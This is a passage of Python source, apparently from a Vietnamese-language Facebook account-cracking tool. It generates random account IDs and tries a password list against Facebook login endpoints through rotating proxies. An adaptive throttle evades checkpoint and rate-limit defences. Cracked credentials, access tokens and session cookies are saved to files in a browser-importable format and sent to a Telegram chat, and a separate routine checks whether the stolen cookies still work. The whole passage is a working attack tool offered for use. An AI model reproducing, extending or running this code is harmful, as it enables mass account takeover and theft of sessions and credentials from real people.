    print(f"  {G}[+] Ctrl+C de dung bot va quay lai menu.{R}")
    try:
        while True:
            time.sleep(0.5)
    except KeyboardInterrupt:
        BOT.stop()
        print(f"\n{Y}Da dung bot.{R}")
        time.sleep(0.6)


# --------------------------------------------------------------------------
# PROXY POOL
# --------------------------------------------------------------------------
class ProxyPool:
    def __init__(self, path):
        self.lock = threading.Lock()
        self.items = []
        self.dead = set()
        path = path if os.path.isabs(path) else os.path.join(os.getcwd(), path)
        if os.path.exists(path):
            try:
                with open(path, "r", encoding="utf-8", errors="ignore") as f:
                    for raw in f:
                        p = raw.strip()
                        if not p or p.startswith("#"):
                            continue
                        p = self._norm(p)
                        if p:
                            self.items.append(p)
            except Exception:
                pass
        self.total = len(self.items)

    @staticmethod
    def _norm(p):
        try:
            if "://" in p:
                return p
            parts = p.split(":")
            if len(parts) == 2:
                return f"http://{parts[0]}:{parts[1]}"
            if len(parts) == 4:
                return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
            if len(parts) == 3:
                return f"http://{parts[1]}:{parts[2]}@{parts[0]}"
        except Exception:
            return None
        return None

    def get(self):
        with self.lock:
            alive = [p for p in self.items if p not in self.dead]
        return random.choice(alive) if alive else None

    def mark_bad(self, proxy):
        if not proxy:
            return
        with self.lock:
            self.dead.add(proxy)

    def alive_count(self):
        with self.lock:
            return len(self.items) - len(self.dead)


# --------------------------------------------------------------------------
# THỐNG KÊ / GHI FILE
# --------------------------------------------------------------------------
def out_dir():
    for d in ("/sdcard", os.getcwd()):
        try:
            t = os.path.join(d, ".w_test")
            with open(t, "w") as f:
                f.write("x")
            os.remove(t)
            return d
        except Exception:
            continue
    return os.getcwd()


OUT = out_dir()


# --------------------------------------------------------------------------
# CHỐNG LẶP UID  (mỗi lần chạy = acc mới)
# --------------------------------------------------------------------------
def used_file():
    name = str(CFG.get("used_file") or "used_uids.txt")
    return name if os.path.isabs(name) else os.path.join(OUT, name)


_used_cache = None
_used_lock = threading.RLock()


def used_uids():
    """Tập UID đã quét ở mọi lần chạy trước (đọc 1 lần rồi cache).

    Gồm: used_uids.txt + các file kết quả cũ (LIVE / CP / BAD) + tên file cookie,
    nên acc nào đã ra kết quả rồi thì không bao giờ bị quét lại lần nữa.
    """
    global _used_cache
    with _used_lock:
        if _used_cache is not None:
            return _used_cache
        s = set()
        files = [used_file()]
        for k in ("AHB-LIVE.txt", "AHB-CP.txt", "AHB-BAD.txt"):
            files.append(os.path.join(OUT, k))
        for p in files:
            try:
                with open(p, "r", encoding="utf-8", errors="ignore") as f:
                    for ln in f:
                        v = ln.split("|")[0].strip()
                        if v.isdigit():
                            s.add(v)
            except Exception:
                continue
        d = os.path.join(OUT, str(CFG.get("cookie_dir") or "cookies"))
        try:
            for fn in os.listdir(d):
                if fn.endswith(".json"):
                    v = fn[:-5]
                    if v.isdigit():
                        s.add(v)
        except Exception:
            pass
        _used_cache = s
        return s


def mark_used(uids):
    """Ghi UID vừa đưa vào hàng đợi -> lần chạy sau tự bỏ qua. Trả số UID mới."""
    n = 0
    for u in uids:
        if mark_one(u):
            n += 1
    return n


def mark_one(uid):
    """Ghi 1 UID vào lịch sử. Trả True nếu là UID mới."""
    if not CFG.get("no_repeat", True):
        return False
    uid = str(uid)
    s = used_uids()
    with _used_lock:
        if uid in s:
            return False
        s.add(uid)
        try:
            with open(used_file(), "a", encoding="utf-8") as f:
                f.write(uid + "\n")
                f.flush()
        except Exception:
            pass
    return True


def reset_used():
    """Xoá lịch sử UID (dùng khi muốn quét lại từ đầu)."""
    global _used_cache
    with _used_lock:
        try:
            if os.path.exists(used_file()):
                os.remove(used_file())
        except Exception:
            return False
        _used_cache = None
    return True


class Writer:
    def __init__(self):
        self.lock = threading.Lock()
        self.paths = {
            "ok": os.path.join(OUT, "AHB-OK.txt"),
            "live": os.path.join(OUT, "AHB-LIVE.txt"),
            "full": os.path.join(OUT, "AHB-LIVE-full.txt"),
            "cp": os.path.join(OUT, "AHB-CP.txt"),
            "bad": os.path.join(OUT, "AHB-BAD.txt"),
        }
        self.day_file = os.path.join(OUT, f"LIVE-{datetime.now().strftime('%Y-%m-%d')}.txt")
        self.seen = set()
        self.new_live = 0
        self._load_seen()

    def _load_seen(self):
        """Doc acc da co trong file live tu lan chay truoc -> khong ghi trung."""
        for p in (self.paths["live"], self.day_file):
            try:
                with open(p, "r", encoding="utf-8", errors="ignore") as f:
                    for ln in f:
                        ln = ln.strip()
                        if "|" in ln:
                            parts = ln.split("|")
                            if len(parts) >= 2:
                                self.seen.add(f"{parts[0]}|{parts[1]}")
            except Exception:
                continue

    def write(self, kind, line):
        p = self.paths.get(kind)
        if not p:
            return
        with self.lock:
            try:
                with open(p, "a", encoding="utf-8") as f:
                    f.write(line + "\n")
            except Exception:
                pass

    def live(self, uid, pw, year, info=None):
        """Ghi acc live ra file. Tra False neu uid|pass nay da co tu truoc."""
        if not CFG.get("save_live", True):
            return False
        uid, pw = str(uid), str(pw)
        key = f"{uid}|{pw}"
        with self.lock:
            fresh = key not in self.seen
            self.seen.add(key)
            if not fresh:
                return False
            row = f"{uid}|{pw}|{year or '?'}"
            for p in (self.paths["live"], self.day_file):
                try:
                    with open(p, "a", encoding="utf-8") as f:
                        f.write(row + "\n")
                except Exception:
                    pass
            info = info or {}
            det = " | ".join([
                datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                uid, pw, str(year or "?"),
                str(info.get("name") or ""),
                "2FA" if info.get("twofa") else "-",
                str(info.get("cookie_file") or "-"),
            ])
            try:
                with open(self.paths["full"], "a", encoding="utf-8") as f:
                    f.write(det + "\n")
            except Exception:
                pass
            self.new_live += 1
            return True


def cookie_dir():
    d = os.path.join(OUT, str(CFG.get("cookie_dir") or "cookies"))
    try:
        os.makedirs(d, exist_ok=True)
    except Exception:
        pass
    return d


def parse_login(text):
    """Doc JSON tra ve luc login -> token / cookie / uid / ten neu co."""
    out = {"ok": False, "token": "", "uid": "", "cookies": [],
           "name": "", "twofa": False}
    raw = text or ""
    try:
        obj = json.loads(raw)
    except Exception:
        obj = None
    if isinstance(obj, dict):
        if obj.get("session_key") or (obj.get("access_token") and obj.get("machine_id")):
            out["ok"] = True
            out["token"] = str(obj.get("access_token") or "")
            out["uid"] = str(obj.get("uid") or obj.get("user_id") or "")
            cks = obj.get("session_cookies") or []
            if isinstance(cks, list):
                out["cookies"] = [c for c in cks if isinstance(c, dict)]
            low = raw.lower()
            out["twofa"] = ("twofactor_required" in low or "two_factor" in low)
    return out


def _cookie_exp(v):
    try:
        n = int(float(v))
    except Exception:
        return int(time.time()) + 86400 * 30
    if n > 10 ** 11:      # mili-giay -> giay
        n //= 1000
    return n


def save_cookie(uid, pw, year, info, fp=None, proxy=None):
    """Luu cookie cua acc live ra cookies/<uid>.json + .txt (netscape)."""
    if not CFG.get("save_cookie", True):
        return ""
    uid = str(uid)
    jar = {}
    for c in (info or {}).get("cookies") or []:
        try:
            if not c.get("name"):
                continue
            jar[str(c["name"])] = {
                "value": str(c.get("value") or ""),
                "expires": c.get("expires"),
                "domain": str(c.get("domain") or ".facebook.com"),
                "path": str(c.get("path") or "/"),
                "secure": bool(c.get("secure", True)),
            }
        except Exception:
            continue
    if not jar:
        return ""
    d = cookie_dir()
    json_path = os.path.join(d, f"{uid}.json")
    data = {
        "uid": uid,
        "pass": str(pw),
        "year": str(year or ""),
        "name": str((info or {}).get("name") or ""),
        "saved_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "ua": (fp or {}).get("ua", ""),
        "proxy": proxy or "",
        "session_key_token": (info or {}).get("token", ""),
        "cookies": [{"name": k, "value": v["value"], "expires": v["expires"],
                     "domain": v["domain"], "path": v["path"],
                     "secure": v["secure"]} for k, v in jar.items()],
    }
    try:
        with open(json_path, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
    except Exception:
        return ""
    # netscape format -> import duoc vao trinh duyet / tool khac
    txt_path = os.path.join(d, f"{uid}.txt")
    try:
        with open(txt_path, "w", encoding="utf-8") as f:
            f.write("# Netscape HTTP Cookie File\n")
            for k, v in jar.items():
                f.write("\t".join([
                    v["domain"], "TRUE" if v["domain"].startswith(".") else "FALSE",
                    v["path"], "TRUE" if v["secure"] else "FALSE",
                    str(_cookie_exp(v.get("expires"))), k, v["value"],
                ]) + "\n")
    except Exception:
        pass
    return json_path


def fetch_name(uid, info, fp=None):
    """Lay ten acc = 1 request Graph /me. Loi thi tra chuoi rong."""
    if not CFG.get("fetch_name", True):
        return ""
    tok = (info or {}).get("token") or ""
    if not tok:
        return ""
    try:
        r = requests.get(
            "https://graph.facebook.com/me",
            params={"fields": "name", "access_token": tok, "locale": "en_US"},
            headers={"User-Agent": (fp or {}).get("ua", "Mozilla/5.0")},
            timeout=6,
        )
        js = r.json()
        if isinstance(js, dict) and js.get("name"):
            return str(js["name"])[:80]
    except Exception:
        pass
    return ""


def check_cookie_alive(data):
    """Check 1 acc da luu cookie con song hay chet. Tra (alive, name, via)."""
    uid = str(data.get("uid") or "")
    jar, tok = {}, data.get("session_key_token") or ""
    for c in data.get("cookies") or []:
        if isinstance(c, dict) and c.get("name"):
            jar[str(c["name"])] = str(c.get("value") or "")
    hdr = {"User-Agent": data.get("ua") or "Mozilla/5.0",
           "Accept-Language": "en-US,en;q=0.9"}
    to = int(CFG.get("cookie_check_timeout", 12) or 12)

    if tok:
        try:
            r = requests.get("https://graph.facebook.com/me",
                             params={"fields": "id,name", "access_token": tok},
                             headers=hdr, timeout=to)
            js = r.json()
            if r.status_code == 200 and isinstance(js, dict) and js.get("id"):
                if str(js["id"]) == uid:
                    return True, str(js.get("name") or ""), "token"
        except Exception:
            pass

    if not jar.get("c_user"):
        return False, "", "no_cookie"
    s = None
    try:
        s = requests.Session()
        s.cookies.update(jar)
        r = s.get(f"https://mbasic.facebook.com/profile.php?id={uid}",
                  headers=hdr, timeout=to, allow_redirects=True)
        body, low = (r.text or ""), (r.text or "").lower()
        url = (r.url or "").lower()
        if "checkpoint" in url or "checkpoint" in low:
            return False, "", "checkpoint"
        if "/login" in url and "profile.php" not in url:
            return False, "", "login"
        if uid in body and ("c_user" in low or "logout" in low):
            return True, "", "cookie"
        return False, "", "no_match"
    except Exception:
        return False, "", "net"
    finally:
        try:
            s.close()
        except Exception:
            pass


class Stats:
    def __init__(self):
        self.lock = threading.Lock()
        self.ok = 0
        self.cp = 0
        self.bad = 0
        self.err = 0
        self.nf = 0
        self.done = 0
        self.req = 0
        self.t0 = time.time()

    def hit(self, msg):
        with self.lock:
            self.ok += 1
            self.done += 1
            self.req += 1
        print(f"\r\r{W}>{RD}├Ч{W}<{RD}(AHB) {W}= {G}{msg}{R}")

    def count(self, kind):
        with self.lock:
            setattr(self, kind, getattr(self, kind) + 1)
            self.done += 1
            self.req += 1

    def request(self):
        with self.lock:
            self.req += 1

    def elapsed(self):
        return max(time.time() - self.t0, 0.001)

    def rate(self):
        return self.req / self.elapsed()

    def summary_line(self, delay):
        with self.lock:
            return (
                f"{W}[{PP}{int(self.elapsed())}s{W}] "
                f"{G}OK:{self.ok} {RD}CP:{self.cp} {Y}BAD:{self.bad} "
                f"{PP}ERR:{self.err} {BB}NF:{self.nf} {W}| "
                f"done:{self.done} req/s:{self.rate():.1f} delay:{delay:.2f}s{R}"
            )


# --------------------------------------------------------------------------
# THROTTLE (AIMD)
# --------------------------------------------------------------------------
class Throttle:
    def __init__(self):
        self.lock = threading.Lock()
        self.delay = max(CFG["delay_min"], 0.03)
        self.cp_times = []
        self.paused_until = 0.0

    def wait(self):
        with self.lock:
            d = self.delay
            paused = self.paused_until - time.time()
        if paused > 0:
            time.sleep(min(paused, 5) + random.uniform(0, 1.5))
        if d > 0:
            time.sleep(random.uniform(d * 0.6, d * 1.4))

    def good(self):
        with self.lock:
            self.delay = max(CFG["delay_min"], self.delay * 0.97)

    def pressure(self, mult=1.5):
        with self.lock:
            self.delay = min(CFG["delay_max"], max(self.delay * mult, 0.15))

    def checkpoint(self):
        with self.lock:
            now = time.time()
            self.cp_times = [t for t in self.cp_times if now - t < 20]
            self.cp_times.append(now)
            burst = len(self.cp_times) >= CFG["cp_burst"]
            if burst:
                self.cp_times = []
                self.paused_until = now + CFG["cp_pause"]
                self.delay = min(CFG["delay_max"], max(self.delay * 2, 0.5))
        if burst:
            print(f"\n{RD}[!] CP burst -> nghi {CFG['cp_pause']}s cho IP nguoi lai{R}")

    def value(self):
        with self.lock:
            return self.delay


# --------------------------------------------------------------------------
# REQUEST
# --------------------------------------------------------------------------
def make_session(proxy):
    s = requests.Session()
    adapter = HTTPAdapter(pool_connections=1, pool_maxsize=4, max_retries=0)
    s.mount("https://", adapter)
    s.mount("http://", adapter)
    s.verify = False
    if proxy:
        s.proxies.update({"http": proxy, "https": proxy})
    return s


def do_request(sess, fp, uid, pw, mode):
    data = payload_for(fp, uid, pw)
    if mode == "GET" or (mode == "MIX" and random.random() < 0.5):
        return sess.get(
            URL_GET, params=data, headers=headers_for(fp, form=False),
            timeout=CFG["timeout"], allow_redirects=False,
        )
    return sess.post(
        URL_POST, data=data, headers=headers_for(fp),
        timeout=CFG["timeout"], allow_redirects=False,
    )


# --------------------------------------------------------------------------
# WORKER
# --------------------------------------------------------------------------
def worker(q, throttle, proxies, stats, writer, stop, mode):
    sess = None
    cur_proxy = None
    used = 0
    try:
        while not stop.is_set():
            try:
                uid = q.get_nowait()
            except queue.Empty:
                break

            # ghi lich su ngay: dung giua chung thi lan sau cung khong quet lai acc nay
            try:
                mark_one(uid)
            except Exception:
                pass

            fp = fingerprint()
            pws = pick_passwords(uid, CFG["pw_per_uid"])

            for pw in pws:
                if stop.is_set():
                    break
                for attempt in range(CFG["retry"] + 1):
                    if stop.is_set():
                        break
                    if sess is None or used >= CFG["rotate_after"]:
                        if sess is not None:
                            try:
                                sess.close()
                            except Exception:
                                pass
                        cur_proxy = proxies.get()
                        sess = make_session(cur_proxy)
                        used = 0
                    used += 1
                    throttle.wait()
                    try:
                        r = do_request(sess, fp, uid, pw, mode)
                    except RequestException:
                        stats.request()
                        if cur_proxy:
                            proxies.mark_bad(cur_proxy)
                        try:
                            sess.close()
                        except Exception:
                            pass
                        sess = None
                        throttle.pressure(1.2)
                        time.sleep(random.uniform(0.2, 0.8))
                        continue

                    stats.request()
                    kind = classify(r.text)

                    if r.status_code == 429:
                        kind = "rate"
                    elif r.status_code in (403, 500, 502, 503):
                        kind = "rate" if kind == "unknown" else kind

                    if kind == "ok":
                        throttle.good()
                        year = creationyear(uid)
                        info = parse_login(r.text)
                        name = fetch_name(uid, info, fp)
                        info["name"] = name
                        # gop cookie tu phien request (phong khi response thieu)
                        try:
                            have = {c.get("name") for c in info["cookies"]}
                            for ck in sess.cookies:
                                if ck.name not in have:
                                    info["cookies"].append({
                                        "name": ck.name, "value": ck.value,
                                        "expires": ck.expires, "path": ck.path or "/",
                                        "domain": ck.domain or ".facebook.com",
                                        "secure": bool(ck.secure),
                                    })
                        except Exception:
                            pass
                        try:
                            info["cookie_file"] = save_cookie(
                                uid, pw, year, info, fp, cur_proxy)
                        except Exception:
                            info["cookie_file"] = ""
                        writer.live(uid, pw, year, info)
                        extra = ""
                        if name:
                            extra += f" ({name})"
                        if info["cookie_file"]:
                            extra += " [cookie saved]"
                        stats.hit(f"{uid} = {pw} = {year}{extra}")
                        writer.write("ok", f"{uid}|{pw}|{year}")
                        TELE.send(
                            tele_text(uid, pw, year,
                                      note=f"Ten: {name}" if name else ""),
                            key=uid)
                        stop_uid = True
                        break
                    if kind == "cp":
                        throttle.checkpoint()
                        stats.count("cp")
                        # CP = acc có thật, mật khẩu có thể đúng nhưng bị chặn
                        writer.write("cp", f"{uid}|{pw}|{creationyear(uid)}")
                        if CFG.get("tele_send_cp"):
                            TELE.send(
                                tele_text(uid, pw, creationyear(uid),
                                          tag="⚠️ CHECKPOINT",
                                          note="bi chan, chua xac minh duoc"),
                                key=f"cp|{uid}",
                            )
                        stop_uid = True
                        break
                    if kind == "rate":
                        throttle.pressure(2.0)
                        if cur_proxy:
                            proxies.mark_bad(cur_proxy)
                        try:
                            sess.close()
                        except Exception:
                            pass
                        sess = None
                        stop_uid = False
                        break
                    if kind == "notfound":
                        throttle.good()
                        stats.count("nf")
                        stop_uid = True
                        break
                    if kind == "bad":
                        throttle.good()
                        stats.count("bad")
                        writer.write("bad", f"{uid}|{pw}")
                        stop_uid = False  # thử password tiếp theo
                        break
                    # unknown -> đẩy nhẹ rồi sang password khác
                    throttle.pressure(1.15)
                    stats.count("err")
                    stop_uid = False
                    break
                else:
                    stop_uid = False
                if stop_uid:
                    break
            q.task_done()
    finally:
        if sess is not None:
            try:
                sess.close()
            except Exception:
                pass


# --------------------------------------------------------------------------
# UID
# --------------------------------------------------------------------------
def creationyear(uid):
    uid = str(uid)
    if len(uid) == 15:
        if uid.startswith("100000000"):
            return "2009"
        if uid.startswith(("1000000", "1000001", "1000002", "1000003",
                           "1000004", "1000005")):
            return "2009"
        if uid.startswith(("1000006", "1000007", "1000008", "1000009")):
            return "2010"
        if uid.startswith("100001"):
            return "2010"
        if uid.startswith(("100002", "100003")):
            return "2011"
        if uid.startswith("100004"):
            return "2012"
        if uid.startswith(("100005", "100006")):
            return "2013"
        if uid.startswith(("100007", "100008")):
            return "2014"
        if uid.startswith("100009"):
            return "2015"
        if uid.startswith("10001"):
            return "2016"
        if uid.startswith("10002"):
            return "2017"
        if uid.startswith("10003"):
            return "2018"
        if uid.startswith("10004"):
            return "2019"
        if uid.startswith("10005"):
            return "2020"
        if uid.startswith("10006"):
            return "2021"
        if uid.startswith(("10007", "10008")):
            return "2022"
        if uid.startswith("10009"):
            return "2023"
        return ""
    if len(uid) in (9, 10):
        return "2008"
    if len(uid) == 8:
        return "2007"
    if len(uid) == 7:
        return "2006"
    if len(uid) == 14 and uid.startswith("61"):
        return "2024"
    return ""


SERIES = {
    # khoa (nam tao acc) -> cac tien to UID 15 so tuong ung
    "K10": ["1000006", "1000007", "1000008", "1000009", "100001"],
    "K11": ["100002", "100003"],
    "K12": ["100004"],
}


def gen_series(kind, count):
    """Sinh UID 15 so theo khoa: K10 = 2010, K11 = 2011, K12 = 2012.
    (Da bo dai UID 9-10 so = acc 2008.)
    Moi UID sinh ra deu khong trung nhau VA khong trung UID da quet lan truoc."""
    kind = str(kind).upper()
    if kind not in SERIES and kind != "MIX":
        kind = "MIX"
    out = []
    seen = set(used_uids()) if CFG.get("no_repeat", True) else set()
    guard = 0
    limit = max(1000, count * 60)
    while len(out) < count and guard < limit:
        guard += 1
        key = random.choice(list(SERIES)) if kind == "MIX" else kind
        p = random.choice(SERIES[key])
        uid = p + "".join(random.choices("0123456789", k=15 - len(p)))
        if uid in seen:
            continue
        seen.add(uid)
        out.append(uid)
    return out


def load_uids(path):
    p = path if os.path.isabs(path) else os.path.join(os.getcwd(), path)
    if not os.path.exists(p):
        return []
    skip = used_uids() if CFG.get("no_repeat", True) else set()
    uids, seen = [], set()
    with open(p, "r", encoding="utf-8", errors="ignore") as f:
        for ln in f:
            v = ln.strip().split("|")[0].strip()
            if not v.isdigit():
                continue
            if v in seen or v in skip:
                continue
            seen.add(v)
            uids.append(v)
    return uids


# --------------------------------------------------------------------------
# RUN
# --------------------------------------------------------------------------
def reporter(stats, throttle, stop):
    while not stop.wait(3):
        sys.stdout.write("\r" + stats.summary_line(throttle.value()) + "   ")
        sys.stdout.flush()


def run_engine(uids, mode):
    # --- chong lap: bo UID da quet lan truoc, roi ghi lich su ngay ---
    if CFG.get("no_repeat", True):
        old = used_uids()
        before = len(uids)
        uids = [u for u in uids if str(u) not in old]
        skipped = before - len(uids)
        if skipped:
            print(f"{Y}[*] Bo qua {skipped} UID da quet lan truoc{R}")
        if uids:
            print(f"{BB}[*] {len(uids)} UID moi — se ghi lich su ngay khi bat dau quet{R}")
        if not uids:
            print(f"{RD}[!] Khong con UID moi — tat ca deu da quet roi.{R}")
            print(f"{Y}    Xoa {used_file()} (hoac menu 4 -> 19) neu muon quet lai.{R}")
            input("Enter de quay lai menu...")
            return

    if not uids:
        print(f"{RD}[!] Khong co UID nao.{R}")
        return

    proxies = ProxyPool(CFG["proxy_file"])
    stats = Stats()
    writer = Writer()
    throttle = Throttle()
    stop = threading.Event()
    q = queue.Queue()
    for u in uids:
        q.put(u)

    n = min(CFG["workers"], max(1, len(uids)))
    print(f"\n{W}UIDs:{G} {len(uids)}  {W}| Threads:{G} {n}  "
          f"{W}| Mode:{G} {mode}  {W}| Proxy:{G} {proxies.alive_count()}{R}")
    print(f"{W}Delay:{G} {CFG['delay_min']}-{CFG['delay_max']}s  "
          f"{W}| PW/UID:{G} {CFG['pw_per_uid']}  "
          f"{W}| Output:{G} {OUT}{R}\n")
    print(f"{BB}Acc live -> {writer.paths['live']}")
    print(f"{BB}         -> {writer.day_file}")
    print(f"{BB}         -> {writer.paths['full']}")
    print(f"{BB}Cookie   -> {cookie_dir()}/{R}\n")

    TELE.start()
    if CFG.get("tele_start_msg"):
        TELE.raw(
            f"▶️ BAT DAU QUET\nUID: {len(uids)}\nThread: {n}\n"
            f"Mode: {mode}\nProxy: {proxies.alive_count()}\n"
            f"PW/UID: {CFG['pw_per_uid']}\n"
            f"Gio: {datetime.now().strftime('%H:%M:%S %d/%m/%Y')}"
        )
    elif TELE.enabled():
        print(f"{BB}[tele] Bat: se gui uid|pass|year khi co hit{R}")
    if TELE.enabled():
        print(f"{BB}[tele] Chat: {CFG['chat_id']}  "
              f"(gui ca CP: {'co' if CFG.get('tele_send_cp') else 'khong'}){R}")

    t = threading.Thread(target=reporter, args=(stats, throttle, stop), daemon=True)
    t.start()

    threads = []
    for _ in range(n):
        th = threading.Thread(
            target=worker,
            args=(q, throttle, proxies, stats, writer, stop, mode),
            daemon=True,
        )
        th.start()
        threads.append(th)

    try:
        for th in threads:
            th.join()
    except KeyboardInterrupt:
        print(f"\n{Y}[!] Dung tay...{R}")
        stop.set()

    stop.set()
    time.sleep(0.2)
    sys.stdout.write("\r" + " " * 100 + "\r")
    print(f"\n{LINE}")
    print(stats.summary_line(throttle.value()))
    print(f"{G}OK:{stats.ok}{R}  -> {writer.paths['ok']}")
    print(f"{G}LIVE moi:{writer.new_live}{R} -> {writer.paths['live']}")
    print(f"{G}         -> {writer.day_file}")
    print(f"{G}Cookie:{R} {cookie_dir()}/  "
          f"({len([f for f in os.listdir(cookie_dir()) if f.endswith('.json')]) if os.path.isdir(cookie_dir()) else 0} file)")
    print(f"{RD}CP:{stats.cp}{R}  -> {writer.paths['cp']}")
    print(f"{Y}BAD:{stats.bad}{R} -> {writer.paths['bad']}")
    print(f"{W}Toc do trung binh: {G}{stats.rate():.1f} req/s{R}")
    print(f"{W}Lich su UID da quet: {G}{len(used_uids())}{R} -> {used_file()}")
    print(f"{LINE}\n")

    if TELE.enabled():
        if not TELE.q.empty():
            print(f"{Y}[tele] Dang day not {TELE.q.qsize()} tin con lai...{R}")
        TELE.flush(90)
        TELE.raw(
            f"🏁 XONG\nLIVE: {stats.ok}\nCP: {stats.cp}\nBAD: {stats.bad}\n"
            f"NF: {stats.nf} | ERR: {stats.err}\n"
            f"Thoi gian: {int(stats.elapsed())}s | {stats.rate():.1f} req/s\n"
            f"Tele da gui: {TELE.sent} tin (loi: {TELE.failed})\n"
            f"File: AHB-LIVE.txt + LIVE-{datetime.now().strftime('%Y-%m-%d')}.txt\n"
            f"Cookie: cookies/"
        )
        TELE.flush(30)
        print(f"{G}[tele] Da gui {TELE.sent} tin, loi {TELE.failed}{R}")

    input("Enter de quay lai menu...")


# --------------------------------------------------------------------------
# MENU
# --------------------------------------------------------------------------
def ask_int(prompt, default, lo=1, hi=100000000):
    v = input(prompt).strip()
    if not v:
        return default
    try:
        n = int(v)
        return n if lo <= n <= hi else default
    except Exception:
        return default


def ask_count():
    v = input(f"{W}So luong UID ({G}10000{W}): {R}").strip()
    try:
        return max(1, int(v))
    except Exception:
        return 10000


def pick_uid_source():
    banner()
    print(f"  {RD}(1){W} K10  SERIES 2010   1000006-1000009 / 100001{R}")
    line()
    print(f"  {RD}(2){W} K11  SERIES 2011   100002 / 100003{R}")
    line()
    print(f"  {RD}(3){W} K12  SERIES 2012   100004{R}")
    line()
    print(f"  {RD}(4){W} K10 + K11 + K12  {Y}(tron 3 khoa){R}")
    line()
    print(f"  {RD}(5){W} LOAD TU FILE    {CFG['uids_file']}{R}")
    line()
    c = input(f"{W}CHON: {Y}").strip().upper()
    if c in ("5", "D"):
        u = load_uids(CFG["uids_file"])
        print(f"{G}[+] Doc duoc {len(u)} UID moi{R}  {Y}(da bo UID trung / da quet){R}")
        time.sleep(0.8)
        return u
    c = {"1": "K10", "2": "K11", "3": "K12", "4": "MIX"}.get(c, "MIX")
    n = ask_count()
    u = gen_series(c, n)
    if len(u) < n:
        print(f"{Y}[!] Chi sinh duoc {len(u)}/{n} UID moi.{R}")
    return u


def cookie_paths():
    return {
        "live_all": os.path.join(OUT, "AHB-LIVE.txt"),
        "live_today": os.path.join(OUT, f"LIVE-{datetime.now().strftime('%Y-%m-%d')}.txt"),
        "live_full": os.path.join(OUT, "AHB-LIVE-full.txt"),
        "cookies": cookie_dir(),
    }


def show_paths():
    p = cookie_paths()
    print(f"\n{W}Thu muc:{G} {OUT}{R}")
    print(f"  {W}Live tong   :{G} {p['live_all']}{R}")
    print(f"  {W}Live hom nay:{G} {p['live_today']}{R}")
    print(f"  {W}Live chi tiet:{G} {p['live_full']}{R}")
    print(f"  {W}Cookie thu muc:{G} {p['cookies']}{R}")
    try:
        n = len([f for f in os.listdir(p["cookies"]) if f.endswith(".json")])
    except Exception:
        n = 0
    print(f"  {W}So cookie da luu:{G} {n}{R}")
    try:
        with open(p["live_all"], "r", encoding="utf-8", errors="ignore") as f:
            nl = len([x for x in f if x.strip()])
    except Exception:
        nl = 0
    print(f"  {W}So acc live trong file:{G} {nl}{R}")
    print(f"  {W}Lich su UID :{G} {used_file()}  ({len(used_uids())} uid){R}")
    input(f"\n{W}Enter de quay lai...{R}")


def cookie_check():
    """Doc cookie da luu -> check con live khong, khoi login lai tu dau."""
    d = cookie_dir()
    try:
        files = sorted(f for f in os.listdir(d) if f.endswith(".json"))
    except Exception:
        files = []
    if not files:
        print(f"{Y}[!] Chua co cookie nao trong {d}{R}")
        time.sleep(1.5)
        return

    print(f"\n{W}Check {G}{len(files)}{W} cookie da luu...{R}")
    writer = Writer()
    lock = threading.Lock()
    files_sorted = list(files)
    alive, dead = [], []
    q = queue.Queue()
    for f in files_sorted:
        q.put(f)

    def _run():
        while True:
            try:
                f = q.get_nowait()
            except queue.Empty:
                return
            try:
                with open(os.path.join(d, f), "r", encoding="utf-8") as fh:
                    data = json.load(fh)
            except Exception:
                q.task_done()
                continue
            uid = str(data.get("uid") or f[:-5])
            ok, name, via = check_cookie_alive(data)
            with lock:
                if ok:
                    alive.append((uid, data.get("pass", ""), data.get("year", ""), name, via))
                    print(f"{G}[LIVE]{R} {uid} = {data.get('pass','')} = "
                          f"{data.get('year','')}  ({via})")
                    if name:
                        writer.live(uid, data.get("pass", ""), data.get("year", ""),
                                    {"name": name, "cookie_file": os.path.join(d, f)})
                else:
                    dead.append((uid, via))
                    print(f"{RD}[DIE ]{R} {uid}  ({via})")
            q.task_done()

    ths = [threading.Thread(target=_run, daemon=True) for _ in range(min(10, len(files)))]
    for t in ths:
        t.start()
    for t in ths:
        t.join()

    lp = os.path.join(OUT, "AHB-COOKIE-LIVE.txt")
    dp = os.path.join(OUT, "AHB-COOKIE-DIE.txt")
    try:
        with open(lp, "w", encoding="utf-8") as f:
            for uid, pw, yr, name, via in alive:
                f.write(f"{uid}|{pw}|{yr}\n")
        with open(dp, "w", encoding="utf-8") as f:
            for uid, via in dead:
                f.write(f"{uid}|{via}\n")
    except Exception:
        pass

    print(f"\n{G}LIVE:{len(alive)}{R} -> {lp}")
    print(f"{RD}DIE:{len(dead)}{R} -> {dp}")
    input(f"{W}Enter de quay lai...{R}")


def settings():
    while True:
        banner()
        print(f"  {W}WORKERS        : {G}{CFG['workers']}{R}")
        print(f"  {W}PW / UID       : {G}{CFG['pw_per_uid']}  {Y}(cao = de dinh CP){R}")
        print(f"  {W}DELAY MIN/MAX  : {G}{CFG['delay_min']} / {CFG['delay_max']}s{R}")
        print(f"  {W}ROTATE PROXY   : {G}{CFG['rotate_after']} req{R}")
        print(f"  {W}PROXY FILE     : {G}{CFG['proxy_file']}{R}")
        print(f"  {W}PASSWORDS      : {G}{len(CFG['passwords'])} cai{R}"
              f"  {Y}{', '.join(CFG['passwords'][:5])}...{R}")
        print(f"  {W}TELEGRAM       : {G}{'ON' if CFG['tele_enabled'] else 'OFF'}"
              f"{R}  {W}chat:{G} {CFG['chat_id'] or '---'}{R}")
        print(f"  {W}LUU LIVE FILE  : {G}{'ON' if CFG.get('save_live', True) else 'OFF'}"
              f"{R}  {W}LUU COOKIE:{G} {'ON' if CFG.get('save_cookie', True) else 'OFF'}{R}")
        print(f"  {W}CHONG LAP UID  : {G}{'ON' if CFG.get('no_repeat', True) else 'OFF'}"
              f"{R}  {W}Da quet:{G} {len(used_uids())} uid{R}")
        line()
        print(f"  {Y}(1){W} So thread          {Y}(2){W} PW/UID")
        print(f"  {Y}(3){W} Delay min/max      {Y}(4){W} So request / proxy")
        print(f"  {Y}(5){W} File proxy         {Y}(6){W} Sua password list")
        print(f"  {Y}(7){W} Luu config         {Y}(0){W} Quay lai")
        print(f"  {Y}(8){W} Token / chat ID    {Y}(9){W} Bat/tat gui tele")
        print(f"  {Y}(10){W} Gui ca acc CP     {Y}(11){W} Test Telegram")
        print(f"  {Y}(12){W} Xuat passwords.txt {Y}(13){W} Dung UID lam pass")
